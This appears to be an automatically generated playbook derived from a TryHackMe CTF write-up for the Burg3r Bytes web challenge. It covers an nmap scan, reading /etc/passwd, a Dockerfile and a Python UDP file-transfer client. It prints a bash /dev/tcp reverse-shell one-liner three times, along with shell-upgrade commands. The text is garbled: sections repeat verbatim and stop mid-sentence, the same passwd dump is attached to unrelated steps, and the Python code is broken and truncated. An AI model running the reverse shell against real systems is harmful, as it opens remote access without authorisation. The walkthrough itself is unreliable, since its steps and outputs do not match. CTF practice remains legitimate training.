# TryHackMe | TryHack3M: Burg3r Bytes | Write-Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71242E341E2E3068`
> Repository: url/blog-michweb-de-6d7a62b355
> Original path: https://blog.michweb.de/2024/07/06/tryhackme-tryhack3m-burg3r-bytes-write-up/
> Source: https://blog.michweb.de/2024/07/06/tryhackme-tryhack3m-burg3r-bytes-write-up/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Scenario Burg3r Bytes is a global fast-food giant renowned for its burgers and pizzas. Recently, rumours have surfaced on underground forums about a glitch in Burg3r Byte’s checkout system that allows users to manipulate orders. *Your goal?* Exploit this system to score the ultimate haul: 3 million burgers or pizzas. Challenge Background Burg3r Bytes has recently upgraded its checkout system, implementing a modern digital ordering platform to help streamline operations. This new release offers a first sign-up £10 voucher to spend on any order. There is also a free order promotion for the 3 millionth customer; Burg3r Bytes will pay for all items! However, after rushing deployment, some system

## Concept

Scenario Burg3r Bytes is a global fast-food giant renowned for its burgers and pizzas. Recently, rumours have surfaced on underground forums about a glitch in Burg3r Byte’s checkout system that allows users to manipulate orders. *Your goal?* Exploit this system to score the ultimate haul: 3 million burgers or pizzas. Challenge Background Burg3r Bytes has recently upgraded its checkout system, implementing a modern digital ordering platform to help streamline operations. This new release offers a first sign-up £10 voucher to spend on any order. There is also a free order promotion for the 3 millionth customer; Burg3r Bytes will pay for all items! However, after rushing deployment, some system

## Objective

Reproduce the documented solution for TryHackMe | TryHack3M: Burg3r Bytes | Write-Up and recover the flag.

## Prerequisites

- Install: apt-get install -y python3 python3-pip python3-dev cron vim

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What is the web app flag?
- What is the host flag?
- What is the host flag? (command 2)
- What is the host flag? (command 3)

## Tools

nmap, python, file, docker, pycryptodome

## Phases

### flag_recovery: What is the web app flag?

Running an nmap scan on the target machine.* Port 22 and 80 were open, which made me assume this challenge would involve some advanced techniques on that one web service at port 80 and on that server on port 22, instead of doing a series of smaller techniques across many different ports. Also, a Python web server is noteworthy, too. First impression of the web service.* The web service presented a food shop with six food items and some text reviews. With a balance of £9.99, I could not buy anyth

```bash
nmap -sV {target_ip}
```

**Expected:** shown here, nor was the total price of my order.

### flag_recovery: What is the host flag?

Now, to get the host file, I assumed I would need to get some access to the server by either reading from the passwd file and cracking the password for a user, or by using a reverse shell. Using cat /etc/passwd, I got these values. The /etc/shadow file didn’t result in anything either. So I tried some basic reverse shell constructed with https://www.revshells.com/. Getting my own IP address.* Starting a listener for the reverse shell.* Reverse shell: /bin/bash -i >& /dev/tcp/{target_ip}/4444 0>&1

```python
python3 -c 'import pty; pty.spawn("/bin/bash")'
CTRL+Z

stty raw -echo && fg
ls

export SHELL=/bin/bash
export TERM=screen
stty rows 38 columns 116
reset
```

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin

### flag_recovery: What is the host flag? (command 2)

Now, to get the host file, I assumed I would need to get some access to the server by either reading from the passwd file and cracking the password for a user, or by using a reverse shell. Using cat /etc/passwd, I got these values. The /etc/shadow file didn’t result in anything either. So I tried some basic reverse shell constructed with https://www.revshells.com/. Getting my own IP address.* Starting a listener for the reverse shell.* Reverse shell: /bin/bash -i >& /dev/tcp/{target_ip}/4444 0>&1

Documented artifact:
FROM ubuntu:20.04

RUN apt-get update -y && \
    apt-get install -y python3 python3-pip python3-dev cron vim

COPY ./requirements.txt /app/requirements.txt

WORKDIR /app

RUN echo "<REDACTED_FLAG>" >> /app/flag.txt

RUN pip install -r requirements.txt

COPY . /app

RUN chmod 644 /app/cron/client_py.py
RUN crontab /app/cron/crontab

ENTRYPOINT [ "python3" ]

CMD [ "app.py" ]

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin

### flag_recovery: What is the host flag? (command 3)

Now, to get the host file, I assumed I would need to get some access to the server by either reading from the passwd file and cracking the password for a user, or by using a reverse shell. Using cat /etc/passwd, I got these values. The /etc/shadow file didn’t result in anything either. So I tried some basic reverse shell constructed with https://www.revshells.com/. Getting my own IP address.* Starting a listener for the reverse shell.* Reverse shell: /bin/bash -i >& /dev/tcp/{target_ip}/4444 0>&1

```python
import sys                                                                                                       
import socket                                                                                                    
from Crypto.PublicKey import RSA                                                                                 
from Crypto.Cipher import PKCS1_OAEP                                                                             
from Crypto.Signature import pss                                                                                 
from Crypto.Hash import SHA256                                                                                   
import binascii
import base64

MAX_SIZE = 200

opcodes = {
    'read': 1,
    'write': 2,
    'data': 3,
    'ack': 4,
    'error': 5
}

mode_strings = ['netascii', 'octet', 'mail']

with open("client.key", "rb") as f:
    data = f.read()
    privkey = RSA.import_key(data)

with open("client.crt", "rb") as f:
    data = f.read()
    pubkey = RSA.import_key(data)

try:
    with open("server.crt", "rb") as f:
        data = f.read()
        server_pubkey = RSA.import_key(data)
except:
    server_pubkey = False

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(3.0)
server_address = (sys.argv[1], int(sys.argv[2]))

def encrypt(s, pubkey):
    cipher = PKCS1_OAEP.new(pubkey)
    return cipher.encrypt(s)

def decrypt(s, privkey):
    cipher = PKCS1_OAEP.new(privkey)
    return cipher.decrypt(s)

def send_rrq(filename, mode, signature, server):
    rrq = bytearray()
    rrq.append(0)
    rrq.append(opcodes['read'])
    rrq += bytearray(filename)
    rrq.append(0)
    rrq += bytearray(mode)
    rrq.append(0)
    rrq += bytearray(signature)
    rrq.append(0)
    sock.sendto(rrq, server)
    return True

def send_wrq(filename, mode, server):
    wrq = bytearray()
    wrq.append(0)
    wrq.append(opcodes['write'])
    wrq += bytearray(filename)
    wrq.append(0)
    wrq += bytearray(mode)
    wrq.append(0)
    sock.sendto(wrq, server)
    return True

def send_ack(block_number, server):
    if len(block_number) != 2:
        print('Error: Block number must be 2 bytes long.')
        return False
    ack = bytearray()
    ack.append(0)
    ack.append(opcodes['ack'])
    ack += bytearray(block_number)
    sock.sendto(ack, server)
    return True

def send_error(server, code, msg):
    err = bytearray()
    err.append(0)
    err.append(opcodes['error'])
    err.append(0)
    err.append(code & 0xff)
    pkt += bytearray(msg + b'\0')
    sock.sendto(pkt, server)

def send_data(server, block_num, block):
    if len(block_num) != 2:
        print('Error: Block number must be 2 bytes long.')
        return False
    pkt = bytearray()
    pkt.append(0)
    pkt.append(opcodes['data'])
    pkt += bytearray(block_num)
    pkt += bytearray(block)
    sock.sendto(pkt, server)

def get_file(filename, mode):
    h = SHA256.new(filename)
    signature = base64.b64encode(pss.new(privkey).sign(h))

    send_rrq(filename, mode, signature, server_address)
    
    file = open(filename, "wb")

    while True:
        data, server = sock.recvfrom(MAX_SIZE * 3)

        if data[1] == opcodes['error']:
            error_code = int.from_bytes(data[2:4], byteorder='big')
            print(data[4:])
            break
        send_ack(data[2:4], server)
        content = data[4:]
        content = base64.b64decode(content)
        content = decrypt(content, privkey)
        file.write(content)
        if len(content)  0:
        b_block_num = block_num.to_bytes(2, 'big')
        block = fdata[:MAX_SIZE]
        block = encrypt(block, server_pubkey)
        block = base64.b64encode(block)
        fdata = fdata[MAX_SIZE:]
        send_data(server, b_block_num, block)
        data, server = sock.recvfrom(MAX_SIZE * 3)
        
        if data != b'\x00\x04' + b_block_num:
            print("Error: Server sent unexpected response")
            return False

        block_num += 1

    if total_len % MAX_SIZE == 0:
        b_block_num = block_num.to_bytes(2, 'big')
        send_data(server, b_block_num, b"")
        data, server = sock.recvfrom(MAX_SIZE * 3)
        
        if data != b'\x00\x04' + b_block_num:
            print("Error: Server sent unexpected response")
            return False

    print(
```

**Expected:** root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin

## Source

- Repository: `url/blog-michweb-de-6d7a62b355`
- Path: `https://blog.michweb.de/2024/07/06/tryhackme-tryhack3m-burg3r-bytes-write-up/`
- Commit: ``
- URL: https://blog.michweb.de/2024/07/06/tryhackme-tryhack3m-burg3r-bytes-write-up/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
